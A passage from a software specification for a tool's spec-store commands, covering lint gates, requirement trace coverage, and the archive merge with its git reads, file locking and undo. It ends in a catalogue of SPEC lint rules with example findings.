on a file system that folds Unicode case (U+017F as `s`, U+212A as `k`, U+0131 and U+0130 as `i`)
and its second is `scenarios` without regard to ASCII case or holds any non-ASCII character, so a
link cannot show whether a hidden scenario of that name exists. Reference links, autolinks and HTML
are not checked. `alz spec archive` rewrites the targets of the blocks it moves ("Archive" 5).

**Gates.** `--change <change-id>` limits lint and trace to one open change. `--gate <gate>`, which
needs `--change`, adds the rules of that gate of §7.15 and of each gate before it:
- from `spec` on (lint): an open marker in a file of the change's folder (SPEC121), a
  `needs requirement` cell in an intake file of a context the change touches (SPEC146), and a change
  without `proposal.md` whose `deltas.md` is not one ADDED or MODIFIED requirement with a `Board:`
  line (SPEC136);
- from `design` on (lint): a change that is not on the fast lane without
  `design.md` (SPEC170), an ADDED or MODIFIED requirement that no `Addresses:` line of the change's
  `design.md` names, in a change that has one (SPEC173), and a requirement the change removes that
  an element of a living architecture still addresses (SPEC174);
- at `plan` and `verify` (trace): each coverage measure that the effective workflow sets for the
  gate (SPEC220), or the defaults of §7.15 when no layer sets the workflow.

A run without `--gate` checks only the rules that hold at every stage.

**Trace.** (TASK-185.4.) Trace runs in each repository and then in the hub, and alz never reads
outside the repository it runs in:
- In a repository without a spec store, `alz spec trace` reads that repository's own test sources,
  OpenAPI contract and Arazzo workflows and writes the repository's *trace report*: each id that a
  test line, an operation's `x-req` or a workflow's `x-req` names, with the path and line that name
  it. It prints the report as JSON on standard output, and the repository's CI keeps it; alz writes
  no file for it. Knowing no requirement list, it judges no coverage.
- In the repository that holds the store, `alz spec trace --change <change-id> [--report <path>]…`
  reads the store, the board, that repository's own test sources, contract and workflows, and each
  trace report that a `--report` names: a file inside that repository, which its CI or a person put
  there; alz fetches nothing. It combines them into the change's coverage. A product with one
  repository needs no report.

The hub run follows each ADDED and MODIFIED requirement of the change to what covers it, by these
links and no others:
- a *task* covers it when one of the task's acceptance criteria starts with the id and `:`
  (`REQ-ORD-004: the total includes tax, …`), as plan-from-spec writes criteria;
- a *test* covers it when a line of a test source holds the id as written; a name such as
  `req_ord_004_total_includes_tax` is not the id and covers nothing;
- an *operation* covers it when its `x-req` in an OpenAPI contract lists the id;
- a *journey* covers it when the `x-req` of an Arazzo workflow lists the id;
- a *scenario* covers it, with `--scenarios`, when the `Covers:` line of a hidden scenario lists
  the id.

A measure's coverage is the number of those requirements that have at least one link of its kind,
out of all of them. It meets a threshold `t` when `covered × 100 ≥ t × total`, so no rounding takes
part, and a change without ADDED or MODIFIED requirements meets every threshold. A requirement
without a link of a measure is a gap, the warning SPEC201 to SPEC205; a measure below the gate's
threshold is the error SPEC220. A requirement that no operation lists is a gap of the operations
measure even when it needs no operation, until the gr-spec formats define how a requirement is
marked client-only. At every stage, a task of the change (a subtask of the task its `Board:` line
names) whose criteria name no id is the warning SPEC211; an id that a criterion, a test, an `x-req`
or a `Covers:` line names and that no living spec and no ADDED or MODIFIED section of an open change
defines is the error SPEC212; a REMOVED requirement of the change that a test, an `x-req` or a
journey still names is the error SPEC213; and a trace report that is not valid JSON or not in the
report format is the error SPEC214. A finding that comes from a report names the report's path, and
the path and line the report records, stripped (class 1). The formats of the trace report and of
the hub's JSON and Markdown reports are TASK-185.4's; every file is read with the limits of "Read
limits" and without following a link.

**Archive.** (Built: TASK-185.3.1 the merge in alz-core, as a plan, and TASK-185.3.2 the git read, the
writes and the command; decision-58, decision-59, decision-60.) `alz spec archive <change-id>
[--dry-run]` merges one open change into the living specs and the living architectures. It runs
the steps below in order and stops after the first step that finds an error, steps 4 to 6
counting as one, so the errors it prints are those of one step; warnings are printed as lint
prints them and never refuse. The date of the archive folder is the UTC day when the run starts.
1. It runs every lint rule on the whole store, without the hidden scenarios, and on the change the
   rules that `--gate design` adds, those of the spec gate included (SPEC121, SPEC136, SPEC146,
   SPEC170, SPEC173 and SPEC174), and refuses on any error: an ADDED id that is used already is
   SPEC112 (SPEC182 for an element), and a MODIFIED or REMOVED id that the living spec lacks is
   SPEC131 (SPEC184 for an element that the living architecture lacks). It keeps the bytes that
   this step read of the files it may write (the `spec.md` and `architecture.md` of each context
   that the change names) and of the change's files, and the later steps work on those bytes.
2. Before any git runs, the change is SPEC306, at the `Based on:` line of the first block that
   needs a 65th pair, counting blocks in path order and then in line order, when its MODIFIED and
   REMOVED blocks need more than 64 distinct pairs of a
   living file and a `Based on` commit, and a folder `specs/archive/<yyyy-mm-dd>-<change-id>/`
   that exists already is SPEC303.
3. For each MODIFIED and REMOVED block, of a requirement or of an element, it reads the context's
   `spec.md` or `architecture.md` as it was at the block's `Based on` commit: each pair once,
   with one `git cat-file blob` (the git call is described below), comparing every block that
   needs it and keeping none of the old text after that. It compares the block there with its
   block now: the lines from its heading to its last line that is not blank, each without its
   line end, so a carriage return and the blank lines after a block make no difference. When they
   differ, or the file at the commit holds no block with that id, another change has modified the
   block first: SPEC301 for a requirement, at the heading of its delta, whose delta is then rebased
   and passes the spec gate again, and SPEC304 for an element, whose design is then rebased and
   passes the design gate again. A file that git cannot give is SPEC302 at the block's `Based on:`
   line: git exits with an error (an unknown commit, a file the commit lacks, a commit that a
   shallow clone does not hold, a blob that a partial clone has not fetched), writes more than
   1048576 bytes, or writes text that is not valid UTF-8. A folder that git does not take as a
   repository is the error `git`, not SPEC302 (below). A change that only adds runs no git.
4. The merge. A block's *section* is the `## Requirements` section of `spec.md` that holds it
   (lint reads every such section of a file that has several) or the `## Elements` section of
   `architecture.md`. Its *span* is its heading and the lines after it up to the next heading of
   level 1 to 3 outside fenced code or the end of its section, and its *content* is the lines of
   its span from its heading to its last line that is not blank. The *text* of a MODIFIED or ADDED
   delta is its content in `deltas.md` or `design.md` less its `Based on:` line and its `Was:`
   lines outside fenced code, each removed with the blank lines right after it, then cut after its
   last line that is not blank, with its links rewritten (step 5) and a line feed after its last
   line when that line has none. Each file is edited in two passes, so no edit lands inside
   another:
   - First, on the file as step 1 read it, the content of the old block of each MODIFIED id is
     replaced in place by the delta's text, the blank lines after the old content staying, and the
     span of the old block of each REMOVED id is deleted, the blank lines after its content
     included. A MODIFIED delta whose text equals the old content leaves the file as it was.
   - Then, on the text that the first pass leaves, the ADDED blocks, in the order of the deltas,
     each as a blank line and its text, go after the last line of the file's last
     `## Requirements` section (or its `## Elements` section) that is not blank, or after the
     section's heading when it has none; the blank lines of the section before the next heading
     stay after them.

   The requirement deltas merge into each context's `spec.md`, and the architecture deltas of
   `design.md` into each context's `architecture.md`. A context that has no `spec.md` gets one for
   its first ADDED requirement, and one that has no `architecture.md` gets one for its first ADDED
   element: the line `# <context> spec` or `# <context> architecture`, a blank line, the line
   `## Requirements` or `## Elements`, and the blocks as above. A file without that heading gets a
   blank line, the heading and the blocks at its end. A file that does not end with a line feed
   gets one before anything is added at its end. Every line end that archive adds is a line feed,
   and the lines of a block keep their own bytes, a carriage return included. Every other byte of
   the file stays as it was. A change without `design.md`, or whose `design.md` has no
   architecture section, changes no `architecture.md`.
5. Links. A merged block moves from `specs/changes/<change-id>/` to `specs/<context>/`, so a
   relative link in it would name another path. In its lines outside fenced code, code spans
   included, each inline link target that lint checks ("Links") is rewritten to name, from
   `specs/<context>/`, the path that it named from the change's folder; a target that names the
   change's folder or a path inside it is rewritten to name the same path inside
   `specs/archive/<yyyy-mm-dd>-<change-id>/`, where it moves. The path is written relative to
   `specs/<context>/`, with `..` for each folder to climb and `.` for that folder itself, and its
   `#` fragment, a final `/` and the `<` and `>` around it are kept. A target that names
   `specs/changes/` itself, the folder of another open change or a path inside it is SPEC307 at its
   line in `deltas.md` or `design.md`, because those folders move or empty as changes are archived.
   Nothing else of the line changes, and reference links, autolinks and HTML, which lint does not
   check, stay as they are. The diff shows each rewritten line.
6. The merged store. Read back with the rules above, each file the merge writes holds exactly the
   planned blocks in their order (its blocks less the REMOVED ones, each MODIFIED one in its place,
   and the ADDED ones at the end of the last section in the order of the deltas); the content of
   each block is exactly its planned text (the delta's text for a MODIFIED or ADDED block, its old
   content for any other); and each line outside the spans the merge touched is inside fenced code
   in the new file exactly when it was in the old one; and every fenced code block that a merged
   block opens closes inside that block. A file that breaks any of these is SPEC305,
   as when a fence that a merged block leaves open swallows the lines after it. Then archive runs
   every lint rule on the store as the merge leaves it, in memory: the merged files, the change's
   files at their path under `archive/`, the other files of the store read again, and no hidden
   scenarios. Each error refuses the archive, with its own rule id and its message followed by
   ` after the merge`, such as
   `error [spec] specs/orders/screens/order-detail.md:14: SPEC144 REQ-ORD-007 is not defined after the merge`
   for an intake file that maps an item to a requirement the change removes; a link into the
   change's old folder (SPEC150) and a merged file larger than 1048576 bytes (SPEC902) are others.
   Each finding names a path and a line as they are now: a line of a merged block at its line in
   `deltas.md` or `design.md`, another line of a merged file at its line in that file before the
   merge, a heading line of a file the merge creates at that file without a line, and a line of
   the change's files at its path under `changes/`. An error in the folder of another open change
   does not refuse the archive: it is printed as a note, `note [spec] <path>:<line>: <rule>
   <message> after the merge`, because that change has to be rebased before its own archive. So
   when one open change removes a block that another modifies or removes, the store is not
   lint-clean after the first is archived until the second is rebased (SPEC131 in its folder); when
   the first only modifies the block, the store stays lint-clean and the second's archive refuses
   with SPEC301 until it is rebased. Archive
   does not read the hidden scenarios: a hidden scenario that covers a requirement the change
   removes is found by the next `alz spec lint --scenarios` (SPEC144).
7. The change's files move to `archive/<yyyy-mm-dd>-<change-id>/`.

It plans every file before it writes one, and on any finding, a conflict (SPEC301) included, writes
nothing. This is the one exception to never overwriting a file alz did not generate (§4.3): it
writes only `spec.md` and `architecture.md` files, creates one only for a context that has none,
creates `specs/archive/` when it is missing, the folder of a context that does not exist (a context's first requirement, or a folder that vanished since the checks) and the temporary files of its writes, and moves only
change folders, all inside `specs/`. The build never writes under `specs/` (§4.5). The same files
on the same day give byte-identical output.

Once the plan is whole and the checks of the first write step below pass, it prints on standard
output a unified diff of each `spec.md` and `architecture.md` it changes or creates, one file after
another in path order, in the form of §10.3 "`alz diff`" (a created file is compared with empty
text), then the lines `rename from specs/changes/<change-id>/` and
`rename to specs/archive/<yyyy-mm-dd>-<change-id>/`. In the diff each control and format character
of a line (the set of §10.1 class 1, a carriage return included, but not the line feed that ends
the line) is written `\u{XXXX}` as in class 2, and each `\` as `\\`, so no escape sequence
reaches the terminal and two lines that differ only by an invisible character never print alike.
`--dry-run` makes the same checks, except that it takes no lock and neither opens nor creates
`specs/archive/`, then stops after the diff and writes nothing. A `specs/` that a dry run cannot open
(a link, or not a folder) is the error `spec` at `specs/`, `cannot open specs/: <cause>`.

A run that writes holds an exclusive lock on the `specs/` folder (`flock` on its handle, without
waiting) from before its first read until after the folder moves. When another process holds it, the
run is the error `spec` at `specs/`, `another alz spec archive is running`, and reads and writes
nothing; a lock that fails for another reason, or a `specs/` that cannot be opened to take it (a link, or
not a folder), is the error `spec` at `specs/`, `cannot lock specs/: <cause>`, and also reads and
writes nothing. Every other folder of `specs/` that the run reads or
writes is opened from that locked handle, never by a path from the repository root again, so when `specs/` is moved or replaced while the
run holds the lock, its writes land in the folder that was locked. Every link of every file of the
store, to a file or to a folder, is looked at (it is present or it is not) from the repository
root when it leaves `specs/`: the folders on the way are opened, no link is followed and no file
is opened. A link that names `specs/` itself (`../`, `./`) is present, as it is for lint. When
`specs/` is missing, the run takes no lock, and the change id names no open change: the usage error
below. Its writes go through the repository-root capability, never through a link (§4.3 "Links"), in
three steps:
- Before it writes any file, it checks that each file it rewrites is a regular file with one link,
  owned by the user alz runs as, whose group is one that user is in (its effective group or one of
  its groups), that holds the bytes it read, all from one `fstat` of the opened file; that nothing
  is at a file it creates or at the archive folder; and that the change's files still hold the bytes
  it read and that no entry was added to the change's folder, a regular file `.gitkeep` excepted, which
  lint ignores and which moves with the folder. A failed check writes nothing and is the error `spec` at the path: `changed since it was
  read; run alz spec archive again`, `has more than one link; archive rewrites only a file with
  one`, `belongs to another user; archive rewrites only files of the user who runs it` or `belongs
  to a group the user who runs it is not in; archive rewrites only files whose group it can keep`.
  Then it opens `specs/changes/`, and opens `specs/archive/` or creates it with mode `0777` less the
  umask.
- It writes the files in path order. A file that exists is written as a temporary file in its
  folder and renamed over it, after checking again, just before the rename, that the file at that
  name is the one it checked, with the same mode, group and bytes. Before the rename the temporary
  file is given the old file's group, with `fchown` and the group from that `fstat`, and then the
  old file's permission bits, less the set-user-id, set-group-id and sticky bits, so a private file
  stays private and a file shared with a group stays shared with that group only. Its owner is the
  user alz runs as. No ACL or extended attribute of the old file is kept, and an ACL that the
  folder passes on to new files (a default ACL) applies to the new file. A `fchown` that fails is a
  write that fails (below). A file it creates is a temporary file
  linked to its name, which fails when anything is there, with mode `0644` less the umask.
- Last, after checking once more that the change's files and folder are as they were read, it moves
  the change's folder into `specs/archive/` with a rename that never replaces a folder that holds
  anything.

Until the folder moves, the change is still open. When a write fails after anything was written, the
creation of `specs/archive/` included, archive undoes what it wrote: it writes each file it rewrote
back from the bytes it read, the same way, while the file at that name is still the one it wrote
with the bytes it wrote; unlinks each file it created while that is still the file it created, with
those bytes; and removes `specs/archive/`, and a context folder it made, when it created them and they are empty. The file is
checked again immediately before each rename or unlink of the undo. A file that was changed after
archive wrote it, one it rewrote or one it created, is left as it is and reported as `could not be
restored: changed since alz spec archive wrote it`, with no advice to delete it. A temporary file or a
folder that it made and cannot remove is reported as `error [spec] <path>: could not be removed:
<cause>; delete it`. The failure is the error `spec` at the path, `cannot be written:
<cause>`, and each file it wrote gets `note [spec] <path>: restored` or `error [spec] <path>: could
not be restored: <cause>; run git restore -- <path>` (for a file it created, `could not be removed:
<cause>; delete it`), with exit 1. A run that is killed while it writes leaves some living files
merged and the change open: `git restore -- <path>` undoes each rewritten file and deleting undoes
each created one, or, when every planned file is written and only the move is missing, `git mv
specs/changes/<change-id> specs/archive/<yyyy-mm-dd>-<change-id>` completes it. A run after a killed
run, or after a file that could not be restored, refuses with SPEC112, SPEC131, SPEC182, SPEC184,
SPEC301 or SPEC304, because the living files hold merged blocks already; only a change whose every
MODIFIED delta equals its old block merges again, to the same bytes. A killed run can also leave a
file `.alz-<pid>-<n>.tmp` in a folder it writes, which lint reports as SPEC102. A complete run that
cannot remove the temporary name of a file it created (the file is linked to its own name
already) is still complete: it prints `warning [spec] <path>: could not be removed: <cause>; delete
it` and exits 0.

The checks, the re-checks and the undo leave a race: a process of the same user that writes to
`specs/` and ignores the advisory lock (an editor, git) can change a file between a check and the
rename or unlink that follows it. The identity checks narrow the window and never close it, and
what such a writer can reach is only what it could already write, inside `specs/`.

The history is read through the git runner of §6 "Git subprocesses": the git found once on
`PATH`, 2.30 or later, with no shell, no terminal and the 2 minute deadline. All git calls of a
run's history reads, the preflight included, share a budget of 300 seconds: each call's deadline is
the shorter of 2 minutes and what is left of it, and a run that uses it up is the error `git`,
`cannot read the history of specs/: git did not finish within 300 seconds`. The check of the git
version (§6) is a call of its own with its own deadline, made before the budget starts and not
counted in it. Before the first
read, one `git rev-parse --git-dir` in the repository root, with `LC_ALL=C` as in §9.4, tells a
folder that git does not take as a repository from a missing file: when it fails, as it does
outside a repository and in one that `safe.directory` does not allow, the run is the error `git`,
`cannot read the history of specs/: git does not take this folder as a repository`, and no block
gets SPEC302. Each read runs
`git -c core.fsmonitor=false cat-file blob --end-of-options <commit>:./specs/<context>/<file>` in
the repository root, with the environment of §9.4's identity calls and `GIT_NO_REPLACE_OBJECTS=1`,
`GIT_NO_LAZY_FETCH=1` and an empty `GIT_ALLOW_PROTOCOL` added. So no replace ref swaps the old
file, and no partial clone fetches it: git from 2.45 on honours `GIT_NO_LAZY_FETCH`, and for an
older git the empty `GIT_ALLOW_PROTOCOL` allows no transport for the fetch (`docs/target-facts.md`
§22). The commit is the 40 or 64 hexadecimal digits that SPEC132, or SPEC180 for an element,
checked, and it follows `--end-of-options`, so git cannot read it as an option. The path is made
of a context name and a fixed file name, and its `./` makes git read it from the repository root
when the repository is a folder of a larger work tree. The call reads no index and runs no hook,
filter, textconv, pager or fsmonitor; its standard error is not printed, and once its output
passes 1048576 bytes the runner ends git's whole process group without reading the rest. A git
that cannot be started, or is older than 2.30, is the error `git` of §6 (`alz needs git 2.30 or later;
found none` for one that cannot be started), and a call that outlives its deadline is the error
`git` with the message `cannot read specs/<context>/<file> at <commit>: git did not finish within
120 seconds`, or, for the preflight, which names no file, `cannot read the history of specs/: git
did not finish within 120 seconds`. A call whose pipe fails, or whose output does not end after git
has exited (a process that git started holds the pipe), is not a short file: it is the error `git`,
`cannot read specs/<context>/<file> at <commit>: the output of git could not be read`, or for the
preflight `cannot read the history of specs/: the output of git could not be read`. Either way
nothing is written. Every `Based on` commit has to be in the clone, so a CI job that runs archive
checks out the full history (in GitHub Actions, `fetch-depth: 0`); in a shallow or partial clone
the blocks whose commit or file it lacks are SPEC302.

After the writes it prints `spec archive: <change-id> archived to
specs/archive/<yyyy-mm-dd>-<change-id>/; <n> files changed`, and after a dry run `spec archive: dry
run; <change-id> would be archived to specs/archive/<yyyy-mm-dd>-<change-id>/ and <n> files would
change; nothing written`, with `file` when `<n>` is 1. On a refusal the findings go to standard
error as lint prints them, no diff is printed, and standard output holds `spec archive: <change-id>
refused with <e> findings; nothing written`, with `finding` when `<e>` is 1. After an error that
stops the run before it writes (the error `git`, a held lock, a failed check, or the error `spec`
of a store that the operating system refuses to read, as for lint), standard output holds nothing.
After a write that fails, it holds the diff and the rename lines, then `spec archive: <change-id>
not archived; the change is still open`. A `<change-id>` that is not a kebab-case name or that
names no open change is a usage error (exit 2, nothing on standard output), as for lint. The exit
codes are those of "Findings". A system clock that gives no date from 1970 on is the error `spec`
`cannot read the date: the clock of the system is before 1970 or too far ahead`, and nothing is
written. On Windows (planned, TASK-175) the command refuses before it reads
anything, with the error `spec` `alz spec archive is not available on Windows`, and exits 69
(§10.1), because its lock, its checks and its folder move rest on folder handles that the Windows
build does not have.

**Contract.** (TASK-185.5.) The contract check runs like trace, in the producing repository and
then in the hub, and never reads outside the repository it runs in. In the producing repository it
compares the OpenAPI contract with a base ref and writes the repository's *contract report*: each
breaking change with the `x-req` ids of its operation. There it also reports an operation added or
changed since the base whose `x-req` is missing, empty or holds an entry that is not an id
(SPEC402). In the repository that holds the store, given that report through `--report <path>`, a
file inside that repository, it reports each breaking change none of whose `x-req` ids has a
MODIFIED or REMOVED delta in an open change (SPEC401; an operation without `x-req` has none), and a
report that is not valid JSON or not in the report format (SPEC403). An operation id is printed
stripped (class 1 of §10.1). How the check tells a breaking change (built in, or a pinned tool whose
download is verified), its command, the report's format and how the hub's result reaches the
producing repository's pull request are decided by TASK-185.5 and written here.

**Read limits.** A file of the store, and a board file, test source, contract file or report that
trace or the contract check reads, is read only when it is a regular file of at most 1048576 bytes, through a
handle opened without following a link. A link (a symbolic link, or on Windows any reparse point)
is SPEC901 and is not followed; a larger file is SPEC902 and is not read; a file that is not valid
UTF-8 is SPEC903. The store is listed up to 10000 entries in all, counted as the folders are listed in the order of
their paths; a folder whose listing does not fit in what is left is not read at all, SPEC904
names `specs/`, and nothing after it is read, so the same store gives the same findings. What the stop kept from being read is undecided, not absent: SPEC101, SPEC112, SPEC131, SPEC144, SPEC147, SPEC172, SPEC174, SPEC175, SPEC181, SPEC182 and SPEC184 do not run on a store that was not walked to its end. A file that is not read leaves the rules that need it undecided, and its
own finding fails the run. Lines have no limit of their own.

**Findings.** Each finding is a diagnostic of §10.1 with the code `spec`, which is in the table of
§10.1: `<level> [spec] <path>:<line>: <rule> <message>` for a line, and
`<level> [spec] <path>: <rule> <message>` for a whole file or a folder, whose path ends in `/`.
`<path>` is the path from the repository root with `/` between segments on every platform, stripped
(class 1). A rule is an error unless the catalogue calls it a warning. Findings are sorted by path
(the bytes of the printed path), then line (none first), then rule id, each (path, line, rule) at
most once, so two runs on the same files print the same bytes. A message names only rule ids, line
numbers, paths (a report's recorded paths among them, stripped), and ids and names that passed the
grammars above; the messages are part of the
contract only where this section quotes them. Each command exits 0 when it found no error, warnings
included, 1 on any error, 2 for a usage error, and 70 on an internal failure (§10.1).

Built for `alz spec lint` (TASK-185.2): the findings go to standard error, and the summary
`spec lint: <n> files read, <e> findings, <m> open clarification markers` (`finding` and `marker` when
the number is 1; `<n>` counts the files of the store that were read) goes to standard output,
followed by one line `  <path>: <k> open clarification markers` for each file with an open marker
(§9.6 "The clarification marker"). The summary says nothing about hidden scenarios, so without
`--scenarios` it shows no scenario name. A rule that finds the same problem in a whole file on
several lines gives one finding, because a finding is one (path, line, rule) at most. A `specs/`
that is missing is SPEC101 at `specs/README.md`. `--change <id>` keeps the findings in
`specs/changes/<id>/`, in `specs/README.md` and at `specs/`, and those of the gate rules, and counts
only that folder's open markers. It also keeps SPEC102 and SPEC901 to SPEC904 wherever they are,
except in the files of another open change other than its `deltas.md` and its `design.md`, because a rule of the change needs the living specs and
architectures, the other changes' `deltas.md` and `design.md` and the archive, and is undecided
without them: a file that is not read fails the run through its own finding (§9.6 "Read limits"), so a
change run never passes having checked nothing; an `<id>` that is not a kebab-case name, one that names no open
change, a `--gate` without `--change` and a gate that is not one of `sources`, `spec`, `design`,
`contract`, `plan`, `build`, `verify` and `release` are usage errors (exit 2, nothing on standard
output). A store
that the operating system refuses to list or read (permission denied, say) ends the run with the
error `spec` at the path, `cannot be read: <cause>`, no rule id and exit 1. `.gitkeep` is ignored when
it is a regular file; a link anywhere in the layout is SPEC901 and any other entry outside it is
SPEC102. A broken `## ADDED`, `## MODIFIED` or `## REMOVED` block in an archived change is read only
for the ids it uses (SPEC112). SPEC111, SPEC112, SPEC131, SPEC144, SPEC172 to SPEC175 and SPEC181 to
SPEC185 are not decided while a file they need was not read. SPEC170, and SPEC136 of a change without
`deltas.md`, read an absence, so a walk that stopped at the entry limit (SPEC904) decides neither: it
did not look in every folder. SPEC113 is not decided while
`specs/README.md` has no usable context table. The images of a link count as links (SPEC150), code
spans are not skipped, and SPEC151 is
raised whether or not `--scenarios` is given, without looking at the folder; the names `specs` and
`scenarios` of its target are compared without regard to ASCII case. A link into `.git`, or whose path
has an empty, `.`, `..` or backslash segment after it is resolved, is SPEC150: no command asks for
such a path. A list position that is not an id, in the `requirements` of front matter, in a
`Covers:` line or in an `Addresses:` line, is SPEC110 (an empty `Covers:` is
SPEC160); a Requirement cell that starts with
`REQ-` and breaks the id grammar is SPEC110, and any other text that is not one id, `needs
requirement` or one marker is SPEC143. A living spec without a `## Requirements` heading has no
requirements and no finding of its own; the ids that intake files and changes name from it are then
SPEC144.

**Rule catalogue.** A rule keeps its id while it exists, a retired id is never given to another
rule, and a new rule gets a new id. SPEC1xx are the lint rules (TASK-185.2), SPEC2xx the trace
rules (TASK-185.4), SPEC3xx the archive rules (TASK-185.3.1, TASK-185.3.2), SPEC4xx the contract rules
(TASK-185.5), and SPEC9xx the files no command can read, shared by all of them. The role is the role
of the gr-spec skill's §8 that owns the fix, which the personal layer's skills use to route a
finding; *author* means the role that writes the file the finding names (the designer for screen
intake; the domain expert for `README.md`, specs, deltas, proposals and text-source intake; the
architect for `design.md` and `architecture.md`; the QA engineer for hidden scenarios). The personal
layer's skills cite these ids.

| Rule | Command | Role | Finds | Example finding |
| --- | --- | --- | --- | --- |
| SPEC101 | lint | domain-expert | `specs/README.md` missing, or its context table missing or malformed; a context or prefix in two rows; a context without its folder, or a folder without its row | `error [spec] specs/README.md:7: SPEC101 the context orders has no folder` |
| SPEC102 | lint | author | an entry of the store outside the layout, or a name outside its grammar | `error [spec] specs/orders/notes.md: SPEC102 not part of the spec store layout` |
| SPEC110 | lint | author | a text where an id belongs that breaks the id grammar, or a requirement heading without an id and a title | `error [spec] specs/orders/spec.md:31: SPEC110 not a requirement id; an id is REQ-<PREFIX>-<number>` |
| SPEC111 | lint | domain-expert | an id defined twice among the living specs | `error [spec] specs/orders/spec.md:58: SPEC111 REQ-ORD-004 is defined twice; first at specs/orders/spec.md:14` |
| SPEC112 | lint, archive | domain-expert | an ADDED id that is used already | `error [spec] specs/changes/refunds/deltas.md:5: SPEC112 REQ-ORD-004 is used already; an id is never reused` |
| SPEC113 | lint | domain-expert | an id whose prefix is not its context's, or no context's | `error [spec] specs/payments/spec.md:9: SPEC113 REQ-ORD-012 does not have the prefix of the context payments` |
| SPEC114 | lint | domain-expert | a sentence in none of the EARS shapes | `error [spec] specs/orders/spec.md:15: SPEC114 REQ-ORD-004 is not in an EARS shape` |
| SPEC115 | lint | domain-expert | an unmeasurable word in a sentence | `error [spec] specs/orders/spec.md:15: SPEC115 REQ-ORD-004 uses the unmeasurable word quickly` |
| SPEC116 | lint | domain-expert | a requirement without a scenario | `error [spec] specs/orders/spec.md:14: SPEC116 REQ-ORD-004 has no scenario` |
| SPEC117 | lint | domain-expert | a scenario that is not well formed | `error [spec] specs/orders/spec.md:22: SPEC117 a scenario needs exactly one When` |
| SPEC120 | lint | author | a clarification marker that is not well formed | `error [spec] specs/orders/screens/order-detail.md:18: SPEC120 a clarification marker without a register id` |
| SPEC121 | lint at the spec gate | domain-expert | an open marker in the change's folder | `error [spec] specs/changes/refunds/deltas.md:12: SPEC121 an open clarification marker; the spec gate needs none` |
| SPEC130 | lint | domain-expert | a `deltas.md` outside the delta grammar | `error [spec] specs/changes/refunds/deltas.md:3: SPEC130 a section other than ADDED, MODIFIED and REMOVED, or out of order` |
| SPEC131 | lint, archive | domain-expert | a MODIFIED or REMOVED id that the living spec of its context lacks | `error [spec] specs/changes/refunds/deltas.md:20: SPEC131 REQ-ORD-019 is not in specs/orders/spec.md` |
| SPEC132 | lint | domain-expert | a MODIFIED or REMOVED block without a valid `Based on:` line | `error [spec] specs/changes/refunds/deltas.md:21: SPEC132 Based on needs a full commit id` |
| SPEC133 | lint | domain-expert | a MODIFIED block without `Was:`, or a REMOVED block without `Reason:` | `error [spec] specs/changes/refunds/deltas.md:30: SPEC133 REQ-ORD-008 is removed without a reason` |
| SPEC134 | lint | domain-expert | an id that appears twice in one change | `error [spec] specs/changes/refunds/deltas.md:44: SPEC134 REQ-ORD-007 appears twice in this change` |
| SPEC135 | lint | domain-expert | a change folder without `deltas.md`, or a `proposal.md` without its heading or its `Board:` line | `error [spec] specs/changes/refunds/proposal.md: SPEC135 no Board line naming the parent task` |
| SPEC136 | lint at the spec gate | domain-expert | a change without `proposal.md` whose `deltas.md` is not one ADDED or MODIFIED requirement with a `Board:` line naming its parent task | `error [spec] specs/changes/fix-tax/deltas.md: SPEC136 the fast lane takes one added or modified requirement and a Board line; write a proposal.md` |
| SPEC140 | lint | author | the front matter of an intake file missing or malformed, without a required key, or with a value outside its rule | `error [spec] specs/orders/screens/order-detail.md:3: SPEC140 kind is not design or product` |
| SPEC141 | lint | author | an intake table missing, or with another header or number of cells | `error [spec] specs/orders/screens/order-detail.md:9: SPEC141 the Fields table does not have the header of the format` |
| SPEC142 | lint | author | an item without its source | `error [spec] specs/orders/screens/order-detail.md:12: SPEC142 the Source cell is not API, computed by API, app or static` |
| SPEC143 | lint | author | an item mapped to neither one id, `needs requirement` nor one marker | `error [spec] specs/orders/sources/S-4.md:11: SPEC143 the item is not mapped to a requirement, needs requirement or a marker` |
| SPEC144 | lint, archive | author | an id in an intake file or a hidden scenario that no living spec and no open change defines | `error [spec] specs/orders/screens/order-detail.md:14: SPEC144 REQ-ORD-031 is not defined` |
| SPEC145 | lint | domain-expert | a Status cell outside the four statuses, or `decided` without who and where | `error [spec] specs/orders/sources/S-4.md:12: SPEC145 decided needs who decided and where` |
| SPEC146 | lint at the spec gate | author | `needs requirement` left in an intake file of a context the change touches | `error [spec] specs/orders/screens/order-detail.md:16: SPEC146 needs requirement is left; the spec gate maps every item` |
| SPEC147 | lint | designer | a state image that is missing or named for another screen | `error [spec] specs/orders/screens/order-detail.md:24: SPEC147 order-detail--empty.png is not in screens/png/` |
| SPEC150 | lint, archive | author | a relative link that does not resolve inside the repository | `error [spec] specs/orders/spec.md:16: SPEC150 the link does not name a file or folder in the repository` |
| SPEC151 | lint | author | a link into `specs/scenarios/` from a file outside it | `error [spec] specs/changes/refunds/proposal.md:9: SPEC151 a link into the hidden scenarios` |
| SPEC160 | lint with `--scenarios` | qa-engineer | a hidden scenario without its heading, its `Covers:` or `Runs against:` line, or one of its sections | `error [spec] specs/scenarios/orders/refund-limit.md: SPEC160 no Judge section` |
| SPEC170 | lint at the design gate | architect | a change not on the fast lane (with `proposal.md`, or without it and breaking SPEC136) and without `design.md` | `error [spec] specs/changes/refunds/design.md: SPEC170 the design gate needs design.md` |
| SPEC171 | lint | architect | a `design.md` outside its grammar | `error [spec] specs/changes/refunds/design.md:31: SPEC171 an architecture section other than ADDED, MODIFIED and REMOVED, or out of order` |
| SPEC172 | lint | architect | a prose `Addresses:` line of `design.md` that names a requirement the change does not add, modify or remove | `error [spec] specs/changes/refunds/design.md:44: SPEC172 REQ-ORD-002 is not a requirement of this change` |
| SPEC173 | lint at the design gate | architect | in a change that has `design.md`, an ADDED or MODIFIED requirement that none of its `Addresses:` lines names | `error [spec] specs/changes/refunds/deltas.md:5: SPEC173 REQ-ORD-021 is not addressed by design.md` |
| SPEC174 | lint at the design gate | architect | a requirement the change removes that an element of a living architecture addresses, while the change's design leaves that element | `error [spec] specs/changes/refunds/deltas.md:30: SPEC174 REQ-ORD-008 is removed and ARC-ORD-003 still addresses it; modify or remove the element in design.md` |
| SPEC175 | lint | architect | an element's `Addresses:` line that names a requirement no living spec defines and the change does not add, or one the change removes | `error [spec] specs/changes/refunds/design.md:58: SPEC175 REQ-ORD-008 is removed by this change, and the element outlives it` |
| SPEC180 | lint | architect | an element block outside its grammar, or an element heading without an id and a title | `error [spec] specs/changes/refunds/design.md:52: SPEC180 a modified element needs a Was line` |
